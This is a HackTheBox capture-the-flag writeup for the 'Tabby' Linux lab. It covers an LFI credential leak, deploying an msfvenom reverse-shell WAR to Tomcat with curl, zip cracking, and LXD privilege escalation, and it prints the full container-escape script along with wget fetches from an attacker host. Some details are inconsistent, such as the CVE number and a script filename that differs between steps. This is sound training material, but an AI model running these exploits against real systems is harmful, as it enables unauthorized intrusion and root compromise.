---
description: >-
  Tabby HackTheBox Easy Linux machine writeup covering local file inclusion (LFI), abusing Tomcat Virtual Host Manager, abusing Tomcat Text-Based Manager - Deploy Malicious War (Curl Method), and LXD exploitation (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Tabby HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/259" %}

{% hint style="warning" %}
**Skills:**

* Local File Inclusion (LFI)
* Abusing Tomcat Virtual Host Manager
* Abusing Tomcat Text-Based Manager - Deploy Malicious War (Curl Method)
* LXD Exploitation (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Creation of the workspace:**

We will establish our workspace by creating three folders to store important content, exploits and reconnaissance results using Nmap.

<figure><img src="../../../.gitbook/assets/image (2370).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Checking the VPN connection to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2371).png" alt="" width="563"><figcaption></figcaption></figure>

**Searching for open ports with Nmap:**

Exploring open ports and exporting to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.194 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2372).png" alt="" width="563"><figcaption></figcaption></figure>

**Scanning open ports with extractPorts:**

Using the extractPorts function to synthetically display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/{BFA1CD5D-7748-4641-9C03-DFAD8AB69D96}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port version scan with Nmap:**

Using Nmap to scan the port version and extract the information into the "targeted" file:

```bash
nmap -sCV -p22,80,8080 10.10.10.194 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2373).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{A239EF23-5885-411A-8319-EB1CD962D75B}.png" alt=""><figcaption></figcaption></figure>

### **Port 80:**

<figure><img src="../../../.gitbook/assets/{5686326E-9AD0-4F76-97C2-DE86DCD0540A}.png" alt=""><figcaption></figcaption></figure>

**Directory search:**

We use Gobuster to search directories on the site:

```bash
gobuster dir -u http://megahosting.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

* **Results:** `assets`, `files`, and `server-status`.

<figure><img src="../../../.gitbook/assets/{787DADF9-C271-43C5-B964-C9BB9DF3D5D9}.png" alt=""><figcaption></figcaption></figure>

Search subdomains:

```bash
gobuster vhost -u http://megahosting.htb -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 | grep -v "400"
```

<figure><img src="../../../.gitbook/assets/image (2375).png" alt=""><figcaption></figcaption></figure>

## Vulnerability LFI:

Access the vulnerable file `new.php` via a `?file` variable in the `statement` folder.

<figure><img src="../../../.gitbook/assets/image (2376).png" alt=""><figcaption></figcaption></figure>

**Testing local file inclusion (LFI)**:

`http://megahosting.htb/news.php?file=../../../../etc/passwd`

<figure><img src="../../../.gitbook/assets/{D84773D7-856D-428F-9FDD-E64DB0DB6AA0}.png" alt=""><figcaption></figcaption></figure>

* **Result:** Access to file `/etc/passwd`, revealing two users: `ash` and `root`.

**Attempt to access Ash's private SSH key**:

`?file=../../../../../../../home/ash/.ssh/id_rsa`

* **Result:** Access denied.

<figure><img src="../../../.gitbook/assets/image (2377).png" alt=""><figcaption></figcaption></figure>

**Search for internal ports** via the `/proc/net/tcp` file to identify hidden services:

<figure><img src="../../../.gitbook/assets/image (2378).png" alt=""><figcaption></figcaption></figure>

**Search for internal ports** via the `/proc/net/tcp` file to identify hidden services:

```bash
curl -s -X GET "http://megahosting.htb/news.php?file=../../../../../../../proc/net/tcp" |
awk 'NR>1 { 
    # Toma el campo local_address
    split($2, addr_port, ":");
    
    # Convierte la dirección a formato IP
    hex_addr = addr_port[1];
    ip = sprintf("%d.%d.%d.%d", 
                 strtonum("0x" substr(hex_addr, 7, 2)), 
                 strtonum("0x" substr(hex_addr, 5, 2)), 
                 strtonum("0x" substr(hex_addr, 3, 2)), 
                 strtonum("0x" substr(hex_addr, 1, 2)));

    # Convierte el puerto a decimal
    port = strtonum("0x" addr_port[2]);
    
    # Imprime el resultado en formato IP:Puerto
    printf "%s:%d\n", ip, port;
}'
```

**Result:** Discovery of internal port `34650`

<figure><img src="../../../.gitbook/assets/image (2379).png" alt="" width="563"><figcaption></figcaption></figure>

### **Exploitation du Virtual Host Manager de Tomcat (Port 8080)**

**Accessing Tomcat** via port 8080 and looking for authentication information. By default, these are stored in `/etc/tomcat9/tomcat-users.xml` or `usr/share/tomcat9/etc/tomcat-users.xml`

<figure><img src="../../../.gitbook/assets/image (2380).png" alt=""><figcaption></figcaption></figure>

**Credentials** found:

`username = tomcat`

`password = $3cureP4s5w0rd123!`

<figure><img src="../../../.gitbook/assets/image (2381).png" alt=""><figcaption></figcaption></figure>

**Attempt to access** `/manager/html` returning 403 error.<br>

<figure><img src="../../../.gitbook/assets/{277ABB6A-B0D7-4AD1-AE99-FC955717ECA7}.png" alt=""><figcaption></figcaption></figure>

1. **Alternative via `/host-manager/html`**, but unable to create an application with a `.war` file.

{% embed url="https://www.certilience.fr/2019/03/tomcat-exploit-variant-host-manager/" %}

<figure><img src="../../../.gitbook/assets/{41962656-3540-4B34-80B9-647AA6E89572}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation du Text-Based Manager de Tomcat**

**List command line applications**:

```bash
curl -u 'tomcat:$3cureP4s5w0rd123!' -s -X GET "http://megahosting.htb:8080/manager/text/list"
```

<figure><img src="../../../.gitbook/assets/image (2382).png" alt=""><figcaption></figcaption></figure>

**Creating a WAR file for Reverse Shell** with `msfvenom`:

{% code overflow="wrap" fullWidth="false" %}
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f war -o reverse.war
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2383).png" alt="" width="563"><figcaption></figcaption></figure>

**Deployment of the WAR file** via Curl:

{% code overflow="wrap" %}
```bash
curl -s -u 'tomcat:$3cureP4s5w0rd123!' "http://megahosting.htb:8080/manager/text/deploy?path=/reverse" --upload-file reverse.war
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2384).png" alt=""><figcaption></figcaption></figure>

**Listening for reverse shell connection**

```bash
nc -nlvp 443 
```

**Reverse shell access** via URL `http://megahosting.htb:8080/reverse`.

<figure><img src="../../../.gitbook/assets/image (2385).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2386).png" alt="" width="563"><figcaption></figcaption></figure>

#### Traitement du Terminal

Once you have access to the Linux server, here are the commands to perform for terminal processing

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### This will allow you to work much more efficiently and, above all, more comfortably. <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

## Privilege Escalation:

**Exploring the `/var/www/html`** folder\
By examining the contents of this folder, we discover a folder `files` containing a save file: `16162020_backup.zip`.

**Transferring the `.zip` file to the local machine**

To facilitate analysis, we transfer the compressed file to our local machine by starting an HTTP server with Python:

```bash
python3 -m http.server 655
```

<figure><img src="../../../.gitbook/assets/{CF8C7E91-3503-4E8C-9C9C-EEA6AABC5318}.png" alt=""><figcaption></figcaption></figure>

### Brute Force .zip File:

**Decompression of file `.zip` - Password Bruteforce**\
The `.zip` file is password protected.

<figure><img src="../../../.gitbook/assets/image (1148).png" alt="" width="563"><figcaption></figcaption></figure>

**Hash extraction with `zip2john`**:

So we will use zip2john to extract the hash

```bash
zip2john 16162020_backup.zip > hash
```

<figure><img src="../../../.gitbook/assets/image (1149).png" alt=""><figcaption></figcaption></figure>

**Password cracking with `john`**:

<pre class="language-bash"><code class="lang-bash"><strong>john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hash
</strong></code></pre>

**Result**: Password found - `admin@it`.

<figure><img src="../../../.gitbook/assets/image (1150).png" alt=""><figcaption></figcaption></figure>

**Content decompression and analysis**\
Use the password to unpack the archive:

<figure><img src="../../../.gitbook/assets/image (1151).png" alt="" width="563"><figcaption></figcaption></figure>

Unzipping creates a `var` folder containing few useful files. However, the `admin@it` password also works for the `ash` user on the target machine.

### Flag User.txt

<figure><img src="../../../.gitbook/assets/image (1152).png" alt="" width="563"><figcaption></figcaption></figure>

### LXD Exploitation:

**Identification de l'appartenance de l'utilisateur `ash` au groupe `lxd`** :

By checking the groups to which the user `ash` belongs, we notice that he is part of the `lxd` group, which allows LXC to be exploited to obtain root privileges.

<figure><img src="../../../.gitbook/assets/image (2387).png" alt=""><figcaption></figcaption></figure>

**Downloading and preparing the exploit**:

Use `searchsploit` to obtain the exploit script for the LXC vulnerability (CVE-2020-16941)

<figure><img src="../../../.gitbook/assets/{FE887AA8-8542-4A4A-A1DA-D821C4ADA147}.png" alt="" width="563"><figcaption></figcaption></figure>

This script allows you to exploit the LXC vulnerability to execute commands with elevated privileges.

**Contenu du script d'exploitation (46978.sh)** :

<pre class="language-bash"><code class="lang-bash">#!/usr/bin/env bash

<strong>function helpPanel(){
</strong>  echo -e "\nUsage:"
  echo -e "\t[-f] Filename (.tar.gz alpine file)"
  echo -e "\t[-h] Show this help panel\n"
  exit 1
}

function createContainer(){
  lxc image import $filename --alias alpine &#x26;&#x26; lxd init --auto
  echo -e "[*] Listing images...\n" &#x26;&#x26; lxc image list
  lxc init alpine privesc -c security.privileged=true
  lxc config device add privesc giveMeRoot disk source=/ path=/mnt/root recursive=true
  lxc start privesc
  lxc exec privesc sh
  cleanup
}

function cleanup(){
  echo -en "\n[*] Removing container..."
  lxc stop privesc &#x26;&#x26; lxc delete privesc &#x26;&#x26; lxc image delete alpine
  echo " [√]"
}

set -o nounset
set -o errexit

declare -i parameter_enable=0; while getopts ":f:h:" arg; do
  case $arg in
    f) filename=$OPTARG &#x26;&#x26; let parameter_enable+=1;;
    h) helpPanel;;
  esac
done

if [ $parameter_enable -ne 1 ]; then
  helpPanel
else
  createContainer
fi
</code></pre>

* The script allows us to create an LXC container with elevated privileges, which allows us to gain root access on the target machine.

**Downloading Alpine image file and script:**

Clone the repository containing the files necessary for exploitation and transfer them to your machine via a local HTTP server.

```bash
git clone https://github.com/saghul/lxd-alpine-builder
```

Start a local HTTP server to serve the file and script

```bash
python3 -m http.server 80
```

On your target machine, download the script and image file:

```bash
cd /tmp
wget http://10.10.14.7/46978.sh
wget http://10.10.14.7/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../../.gitbook/assets/{1C54AE33-E047-4798-8C04-ACDA4DDA239B}.png" alt=""><figcaption></figcaption></figure>

**PATH Update**:

Adapt the `PATH` to ensure that LXC commands are correctly interpreted.

```bash
export PATH=/home/jordan/.local/bin:/snap/bin:/usr/sandbox:/opt/nvim-linux64/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/usr/share/games:/usr/local/sbin:/usr/sbin:/sbin:/opt/kitty/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/home/jordan/.fzf/bin:/usr/local/bin
```

**Running the exploit script**

Run the script with the downloaded Alpine image file to exploit the vulnerability and gain a root shell:

```bash
./lxd.sh -f alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../../.gitbook/assets/{40FA85B2-C6C6-42B7-BA8B-3E519C7A01F9}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2388).png" alt=""><figcaption></figcaption></figure>

To exit the container, simply go to the `/mnt/root` directory.

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2389).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1980878D-751C-4338-8C66-69C65FFF334B}.png" alt="" width="522"><figcaption></figcaption></figure>
